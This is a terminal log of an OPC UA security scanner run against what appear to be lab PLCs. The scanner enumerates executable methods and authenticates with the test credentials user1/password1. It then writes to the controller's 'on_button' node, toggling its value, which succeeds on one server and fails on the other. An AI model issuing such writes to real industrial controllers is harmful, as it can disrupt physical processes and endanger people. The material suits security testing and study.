[*] opc.tcp://plc:4840/ - Name: 0:CreateFile - Id: i=13390
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:CreateDirectory - Id: i=13387
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveSecurityGroup - Id: i=15464
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddSecurityGroup - Id: i=15461
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveSecurityGroup - Id: i=15457
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddSecurityGroup - Id: i=15454
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddDataSetReader - Id: i=21082
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Reset - Id: i=21027
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveDataSetReader - Id: i=21085
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveDataSetWriter - Id: i=17992
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddDataSetWriter - Id: i=17969
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Reset - Id: i=17824
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:SetPosition - Id: i=13618
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Read - Id: i=13610
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:OpenWithMasks - Id: i=13621
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Open - Id: i=13605
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:GetPosition - Id: i=13615
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Write - Id: i=13613
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Close - Id: i=13608
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Acknowledge - Id: i=20198
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Enable - Id: i=20177
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Disable - Id: i=20176
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddComment - Id: i=20178
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Acknowledge - Id: i=19505
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Disable - Id: i=19483
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Enable - Id: i=19484
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddComment - Id: i=19485
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:ResendData - Id: i=12871
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:GetMonitoredItems - Id: i=11489
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RequestServerStateChange - Id: i=12883
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:SetSubscriptionDurable - Id: i=12746
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Reset - Id: i=19621
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:CreateDataSetMirror - Id: i=17389
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:CreateTargetVariables - Id: i=17386
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveRole - Id: i=16000
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddRole - Id: i=15997
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveExtensionField - Id: i=15494
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddExtensionField - Id: i=15491
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Reset - Id: i=18666
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddEndpoint - Id: i=16180
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveEndpoint - Id: i=16182
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveApplication - Id: i=16178
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveIdentity - Id: i=15626
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddApplication - Id: i=16176
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddIdentity - Id: i=15624
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Read - Id: i=11634
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Close - Id: i=11632
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:SetPosition - Id: i=11642
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Write - Id: i=11637
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Open - Id: i=11629
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:GetPosition - Id: i=11639
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Reset - Id: i=19689
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddRole - Id: i=16296
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveRole - Id: i=16299
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Reset - Id: i=19562
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:GetRejectedList - Id: i=12775
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:CreateSigningRequest - Id: i=12731
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:ApplyChanges - Id: i=12734
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:UpdateCertificate - Id: i=12616
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Close - Id: i=13961
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:OpenWithMasks - Id: i=13974
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:SetPosition - Id: i=13971
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Open - Id: i=13958
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Write - Id: i=13966
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:GetPosition - Id: i=13968
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Read - Id: i=13963
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Enable - Id: i=14645
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Disable - Id: i=14646
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Reset - Id: i=15843
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:OneShotShelve - Id: i=2948
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Unshelve - Id: i=2947
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:TimedShelve - Id: i=2949
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Resume - Id: i=2428
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Suspend - Id: i=2427
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Start - Id: i=2426
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Reset - Id: i=2430
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Halt - Id: i=2429
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddWriterGroup - Id: i=17427
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveGroup - Id: i=14225
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddReaderGroup - Id: i=17465
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Reset - Id: i=19253
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:UpdateCredential - Id: i=18006
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:DeleteCredential - Id: i=18008
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddTargetVariables - Id: i=15115
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveTargetVariables - Id: i=15118
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Open - Id: i=11580
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:GetPosition - Id: i=11590
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Write - Id: i=11588
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Close - Id: i=11583
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:SetPosition - Id: i=11593
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Read - Id: i=11585
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:ExportNamespace - Id: i=11615
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddCertificate - Id: i=12548
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveCertificate - Id: i=12550
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:OpenWithMasks - Id: i=12543
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:CloseAndUpdate - Id: i=12546
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveSecurityGroup - Id: i=15917
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddSecurityGroup - Id: i=15914
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:GetSecurityGroup - Id: i=15910
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:GetSecurityKeys - Id: i=15907
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveConnection - Id: i=14432
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddConnection - Id: i=16598
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:SetSecurityKeys - Id: i=17296
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Reset - Id: i=18727
[*] opc.tcp://plc:4840/ - UserExecutable: True


+----------------------+-----------------------------------+
|                      | Results                           |
+======================+===================================+
| Targets scanned      | 1 target(s)                       |
| Anonymous connection | ALLOWED (for 1 targets)           |
| Security mode        | Mode None ALLOWED (for 1 targets) |
| Authentication       | 1 successful authentication(s)    |
| Executable methods   | 289 methods can be executed       |
+----------------------+-----------------------------------+
                                                                                                                                        
┌──(root㉿42fe179373f2)-[/repositories/opcua-scan]
└─# /opt/.venv/bin/python3 ./opcua_scan.py server_config -t '10.11.0.9-hello-scan-output.json' -a Username -u user1 -p password1 -nw



[+] opc.tcp://plc:4840/ - Valid OPC UA response, starting analysis
[*] opc.tcp://plc:4840/ - Available Endpoints:
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[!] opc.tcp://plc:4840/ - Security mode: None_
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[*] opc.tcp://plc:4840/ - Security mode: Sign with Basic256Sha256
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[*] opc.tcp://plc:4840/ - Security mode: SignAndEncrypt with Basic256Sha256
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[*] opc.tcp://plc:4840/ - Security mode: Sign with Aes128_Sha256_RsaOaep
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[*] opc.tcp://plc:4840/ - Security mode: SignAndEncrypt with Aes128_Sha256_RsaOaep
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[+] opc.tcp://plc:4840/ - Successful Username authentication
[*] opc.tcp://plc:4840/ - Interesting Nodes:
[*] opc.tcp://plc:4840/ - Name: 1:on_button - Id: ns=1;s=on_button
[*] opc.tcp://plc:4840/ - ['CurrentRead', 'CurrentWrite']


+----------------------+-----------------------------------+
|                      | Results                           |
+======================+===================================+
| Targets scanned      | 1 target(s)                       |
| Anonymous connection | ALLOWED (for 1 targets)           |
| Security mode        | Mode None ALLOWED (for 1 targets) |
| Authentication       | 1 successful authentication(s)    |
| Writable nodes       | 1 nodes can be modified           |
+----------------------+-----------------------------------+
                                                                                                                                        
┌──(root㉿42fe179373f2)-[/repositories/opcua-scan]
└─# /opt/.venv/bin/python3 ./opcua_scan.py write_data -t '10.11.0.9-hello-scan-output.json' -a Username -u user1 -p password1 -r 'ns=1;s=on>

quote> 
                                                                                                                                        
┌──(root㉿42fe179373f2)-[/repositories/opcua-scan]
└─# /opt/.venv/bin/python3 ./opcua_scan.py write_data -t '10.11.0.9-hello-scan-output.json' -a Username -u user1 -p password1 -r 'ns=1;s=on_button' --data False

['opc.tcp://plc:4840/']


[+] opc.tcp://plc:4840/ - Valid OPC UA response, starting analysis
[*] opc.tcp://plc:4840/ - Available Endpoints:
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[!] opc.tcp://plc:4840/ - Security mode: None_
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[*] opc.tcp://plc:4840/ - Security mode: Sign with Basic256Sha256
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[*] opc.tcp://plc:4840/ - Security mode: SignAndEncrypt with Basic256Sha256
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[*] opc.tcp://plc:4840/ - Security mode: Sign with Aes128_Sha256_RsaOaep
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[*] opc.tcp://plc:4840/ - Security mode: SignAndEncrypt with Aes128_Sha256_RsaOaep
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[+] opc.tcp://plc:4840/ - Successful Username authentication
[*] opc.tcp://plc:4840/ - Previous value at address ns=1;s=on_button: True
False
[*] opc.tcp://plc:4840/ - Successful write of data False at address ns=1;s=on_button
                                                                                                                                        
┌──(root㉿42fe179373f2)-[/repositories/opcua-scan]
└─# /opt/.venv/bin/python3 ./opcua_scan.py write_data -t '10.11.0.9-hello-scan-output.json' -a Username -u user1 -p password1 -r 'ns=1;s=on_button' --data True 

['opc.tcp://plc:4840/']


[+] opc.tcp://plc:4840/ - Valid OPC UA response, starting analysis
[*] opc.tcp://plc:4840/ - Available Endpoints:
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[!] opc.tcp://plc:4840/ - Security mode: None_
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[*] opc.tcp://plc:4840/ - Security mode: Sign with Basic256Sha256
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[*] opc.tcp://plc:4840/ - Security mode: SignAndEncrypt with Basic256Sha256
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[*] opc.tcp://plc:4840/ - Security mode: Sign with Aes128_Sha256_RsaOaep
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[*] opc.tcp://plc:4840/ - Security mode: SignAndEncrypt with Aes128_Sha256_RsaOaep
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[+] opc.tcp://plc:4840/ - Successful Username authentication
[*] opc.tcp://plc:4840/ - Previous value at address ns=1;s=on_button: False
True
yeah
[*] opc.tcp://plc:4840/ - Successful write of data True at address ns=1;s=on_button
                                                                                                                                        
┌──(root㉿42fe179373f2)-[/repositories/opcua-scan]
└─# /opt/.venv/bin/python3 ./opcua_scan.py server_config -t '10.11.0.20-hello-scan-output.json' -a Username -u user1 -p password1



[+] opc.tcp://10.11.0.20:4840/freeopcua/server/ - Valid OPC UA response, starting analysis
[*] opc.tcp://10.11.0.20:4840/freeopcua/server/ - Available Endpoints:
[*] opc.tcp://10.11.0.20:4840/freeopcua/server/ - ----------------------------------------
[*] opc.tcp://10.11.0.20:4840/freeopcua/server/ - Endpoint: opc.tcp://10.11.0.20:4840/freeopcua/server/
[*] opc.tcp://10.11.0.20:4840/freeopcua/server/ - Security mode: SignAndEncrypt with Basic256Sha256
[!] opc.tcp://10.11.0.20:4840/freeopcua/server/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://10.11.0.20:4840/freeopcua/server/ - ----------------------------------------
[-] opc.tcp://10.11.0.20:4840/freeopcua/server/ - Username authentication failed : No matching endpoints: 1, http://opcfoundation.org/UA/SecurityPolicy#None


+----------------------+---------------------------------------------+
|                      | Results                                     |
+======================+=============================================+
| Targets scanned      | 1 target(s)                                 |
| Anonymous connection | ALLOWED (for 1 targets)                     |
| Security mode        | Mode None NOT ALLOWED (SignAndEncrypt only) |
| Authentication       | 0 successful authentication(s)              |
+----------------------+---------------------------------------------+
                                                                                                                                        
┌──(root㉿42fe179373f2)-[/repositories/opcua-scan]
└─# /opt/.venv/bin/python3 ./opcua_scan.py server_config -t '10.11.0.20-hello-scan-output.json' -a Username -u user1 -p password1 -ne



[+] opc.tcp://10.11.0.20:4840/freeopcua/server/ - Valid OPC UA response, starting analysis
[*] opc.tcp://10.11.0.20:4840/freeopcua/server/ - Available Endpoints:
[*] opc.tcp://10.11.0.20:4840/freeopcua/server/ - ----------------------------------------
[*] opc.tcp://10.11.0.20:4840/freeopcua/server/ - Endpoint: opc.tcp://10.11.0.20:4840/freeopcua/server/
[*] opc.tcp://10.11.0.20:4840/freeopcua/server/ - Security mode: SignAndEncrypt with Basic256Sha256
[!] opc.tcp://10.11.0.20:4840/freeopcua/server/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://10.11.0.20:4840/freeopcua/server/ - ----------------------------------------
[-] opc.tcp://10.11.0.20:4840/freeopcua/server/ - Username authentication failed : No matching endpoints: 1, http://opcfoundation.org/UA/SecurityPolicy#None


+----------------------+---------------------------------------------+
|                      | Results                                     |
+======================+=============================================+
| Targets scanned      | 1 target(s)                                 |
| Anonymous connection | ALLOWED (for 1 targets)                     |
| Security mode        | Mode None NOT ALLOWED (SignAndEncrypt only) |
| Authentication       | 0 successful authentication(s)              |
| Executable methods   | 0 methods can be executed                   |
+----------------------+---------------------------------------------+
                                                                                                                                        
┌──(root㉿42fe179373f2)-[/repositories/opcua-scan]
└─# /opt/.venv/bin/python3 ./opcua_scan.py server_config -t '10.11.0.20-hello-scan-output.json' -a Username -u user1 -p password1 -nw



[+] opc.tcp://10.11.0.20:4840/freeopcua/server/ - Valid OPC UA response, starting analysis
[*] opc.tcp://10.11.0.20:4840/freeopcua/server/ - Available Endpoints:
[*] opc.tcp://10.11.0.20:4840/freeopcua/server/ - ----------------------------------------
[*] opc.tcp://10.11.0.20:4840/freeopcua/server/ - Endpoint: opc.tcp://10.11.0.20:4840/freeopcua/server/
[*] opc.tcp://10.11.0.20:4840/freeopcua/server/ - Security mode: SignAndEncrypt with Basic256Sha256
[!] opc.tcp://10.11.0.20:4840/freeopcua/server/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://10.11.0.20:4840/freeopcua/server/ - ----------------------------------------
[-] opc.tcp://10.11.0.20:4840/freeopcua/server/ - Username authentication failed : No matching endpoints: 1, http://opcfoundation.org/UA/SecurityPolicy#None


+----------------------+---------------------------------------------+
|                      | Results                                     |
+======================+=============================================+
| Targets scanned      | 1 target(s)                                 |
| Anonymous connection | ALLOWED (for 1 targets)                     |
| Security mode        | Mode None NOT ALLOWED (SignAndEncrypt only) |
| Authentication       | 0 successful authentication(s)              |
| Writable nodes       | 0 nodes can be modified                     |
+----------------------+---------------------------------------------+
                                                                                                                                        
┌──(root㉿42fe179373f2)-[/repositories/opcua-scan]
└─# /opt/.venv/bin/python3 ./opcua_scan.py write_data -t '10.11.0.20-hello-scan-output.json' -a Username -u user1 -p password1 -r 'ns=1;s=on>

quote> /opt/.venv/bin/python3 ./opcua_scan.py write_data -t '10.11.0.20-hello-scan-output.json' -a Username -u user1 -p password1 -r 'ns=1;s=on_button' --data False

                                                                                                                                        
┌──(root㉿42fe179373f2)-[/repositories/opcua-scan]
└─# 
                                                                                                                                        
┌──(root㉿42fe179373f2)-[/repositories/opcua-scan]
└─# /opt/.venv/bin/python3 ./opcua_scan.py write_data -t '10.11.0.20-hello-scan-output.json' -a Username -u user1 -p password1 -r 'ns=1;s=on_button' --data False

['opc.tcp://10.11.0.20:4840/freeopcua/server/']


[+] opc.tcp://10.11.0.20:4840/freeopcua/server/ - Valid OPC UA response, starting analysis
[*] opc.tcp://10.11.0.20:4840/freeopcua/server/ - Available Endpoints:
[*] opc.tcp://10.11.0.20:4840/freeopcua/server/ - ----------------------------------------
[*] opc.tcp://10.11.0.20:4840/freeopcua/server/ - Endpoint: opc.tcp://10.11.0.20:4840/freeopcua/server/
[*] opc.tcp://10.11.0.20:4840/freeopcua/server/ - Security mode: SignAndEncrypt with Basic256Sha256
[!] opc.tcp://10.11.0.20:4840/freeopcua/server/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://10.11.0.20:4840/freeopcua/server/ - ----------------------------------------
[-] opc.tcp://10.11.0.20:4840/freeopcua/server/ - Username authentication failed : No matching endpoints: 1, http://opcfoundation.org/UA/SecurityPolicy#None



